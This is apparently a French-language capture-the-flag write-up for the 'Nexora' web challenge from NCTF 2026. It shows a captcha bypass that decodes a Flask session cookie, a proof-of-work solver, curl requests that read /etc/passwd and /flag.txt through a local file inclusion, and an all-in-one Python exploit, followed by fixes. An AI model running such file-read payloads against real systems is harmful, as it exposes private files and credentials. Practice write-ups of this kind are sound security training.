---
title: "NCTF 2026 : Nexora (LFI via le chemin de la photo de profil)"
description: "Le serveur va chercher la photo de profil à partir d'un chemin : il suffit de lui donner celui du flag."
date: 2026-11-30 10:20:00 +0000
categories: [Writeups, NCTF 2026]
hidden: true
tags: [ctf, nctf, web]
---

## Résumé du challenge

| Attribut | Détails |
|:---|:---|
| **Événement** | NCTF 2026 (CTF national du Togo) |
| **Catégorie** | Web |
| **Flag** | `NCTF{dcad4d8e30e30fa0a33661bb}` |
| **Résolu par** | **5KY11D01** |

---

![Nexora : aperçu](/assets/img/posts/nctf/nctf-nexora-01-brief.svg){: .shadow .rounded-10 }


### Write-up de Nexora

Nexora est une petite application de messagerie. Au lieu d'envoyer un fichier image, elle demande un **chemin** vers l'image, et c'est le serveur qui va la chercher. Le champ est libellé « **chemin** de la photo de profil », pas « URL », et c'est l'indice : un chemin peut être un fichier local comme `/flag.txt`. Le serveur ne valide ni le schéma ni le dossier autorisé, d'où une **Local File Inclusion (LFI)**. Deux obstacles gardent la fonctionnalité : un captcha et une preuve de travail (PoW), tous deux contournables automatiquement.

> L'URL d'instance ci-dessous est propre à chaque joueur et éphémère.
{: .prompt-info }

#### L'API

- `GET /api/captcha` génère un captcha et pose le cookie `session` ;
- `POST /api/verify` avec `{"answer": "..."}` valide le captcha ;
- `GET /api/pow/challenge` renvoie le challenge de preuve de travail ;
- `POST /api/avatar` avec `{"url": "...", "pow": {...}}` est l'endroit où le serveur va chercher la « photo ». C'est la cible.

#### Contourner le captcha

Le cookie `session` de Flask est `PAYLOAD.TIMESTAMP.SIGNATURE` ; le payload est du base64 (pas chiffré). Le développeur y a stocké la réponse du captcha en clair, donc on la lit au lieu de la résoudre :

```python
import requests, base64, json
s = requests.Session(); s.verify = False
s.get("https://<instance>.t.ctf.tg/api/captcha")
cookie = s.cookies.get("session")
payload = cookie.split(".")[0]; payload += "=" * (-len(payload) % 4)
print(json.loads(base64.urlsafe_b64decode(payload)))
# {'captcha_answer': 7, 'pow_difficulty': 4, ...}
```

#### Résoudre la PoW

Trouver un `nonce` tel que `sha256("challenge:nonce")` commence par `difficulty` zéros :

```python
import hashlib
def solve_pow(ch, diff):
    n = 0
    while not hashlib.sha256(f"{ch}:{n}".encode()).hexdigest().startswith("0"*diff):
        n += 1
    return n
```

#### LFI, pas SSRF

Toutes les cibles réseau (`http://localhost`, `http://127.0.0.1:6379`, noms d'hôtes Docker, serveurs externes) renvoyaient « image non trouvée » : le serveur n'a pas de sortie réseau. Mais un **chemin de fichier local** fonctionnait :

```bash
curl -s -b /tmp/c.jar -X POST https://<instance>.t.ctf.tg/api/avatar \
     -H "Content-Type: application/json" \
     --data-binary '{"url":"/etc/passwd","pow":{"challenge":"...","nonce":"12345"}}'
# {"data":"root:x:0:0:root:/root:/bin/bash\n...","ok":true,"type":"text"}
```

Quand le fichier n'est pas une image, l'app renvoie son contenu en texte (`type:"text"`). Lecture de `/flag.txt` :

```bash
curl -s -b /tmp/c.jar -X POST https://<instance>.t.ctf.tg/api/avatar \
     -H "Content-Type: application/json" \
     --data-binary '{"url":"/flag.txt","pow":{"challenge":"...","nonce":"..."}}'
# {"data":"NCTF{dcad4d8e30e30fa0a33661bb}","ok":true,"type":"text"}
```

**Flag :** `NCTF{dcad4d8e30e30fa0a33661bb}`

#### Exploit tout-en-un (condensé)

```python
import re, json, base64, hashlib, requests, urllib3
urllib3.disable_warnings()

def solve(base, path="/flag.txt"):
    s = requests.Session(); s.verify = False; base = base.rstrip("/")
    # captcha : lire la reponse dans le cookie, puis valider
    s.get(f"{base}/api/captcha")
    p = s.cookies.get("session").split(".")[0]; p += "=" * (-len(p) % 4)
    ans = json.loads(base64.urlsafe_b64decode(p))["captcha_answer"]
    s.post(f"{base}/api/verify", json={"answer": str(ans)})
    # pow + lecture
    d = s.get(f"{base}/api/pow/challenge").json()
    n = 0
    while not hashlib.sha256(f'{d["challenge"]}:{n}'.encode()).hexdigest().startswith("0"*d["difficulty"]):
        n += 1
    r = s.post(f"{base}/api/avatar",
               json={"url": path, "pow": {"challenge": d["challenge"], "nonce": str(n)}})
    data = r.json().get("data", "")
    print(re.search(r"NCTF\{[^}]*\}", data) or data)

solve("https://<instance>.t.ctf.tg")
```

#### La logique et les failles

Le cœur est une **confusion volontaire entre URL et chemin de fichier** : le serveur lit lui-même un « chemin » fourni par l'utilisateur et ne distingue ni `https://...` de `/flag.txt`, ni ne valide le schéma ou le dossier autorisé, d'où une **LFI**. Deux failles secondaires : la réponse du captcha est stockée en clair dans le cookie Flask (le captcha est donc inutile), et la PoW ne limite que le débit (triviale à brute-forcer).

#### Comment corriger toutes les failles

- **LFI / champ avatar :** ne jamais laisser le serveur lire un chemin fourni par l'utilisateur. Pour une URL d'image, imposer `https://` uniquement, interdire les chemins locaux et `file:`/`gopher:`/`data:`, résoudre et vérifier l'IP de destination (anti-SSRF), valider le type MIME, et idéalement re-encoder l'image côté serveur. Confiner la lecture à un dossier dédié.
- **Captcha dans le cookie :** garder la réponse attendue côté serveur uniquement.
- **PoW :** la garder comme anti-spam de débit, jamais comme sécurité ; la vraie sécurité est la validation des entrées.
- **Secrets système :** ne pas laisser `/flag.txt` lisible par le compte de l'app ; appliquer le moindre privilège et isoler l'app.


![Nexora : exécution](/assets/img/posts/nctf/nctf-nexora-02-run.svg){: .shadow .rounded-10 }

---

*Challenge résolu par **5KY11D01***
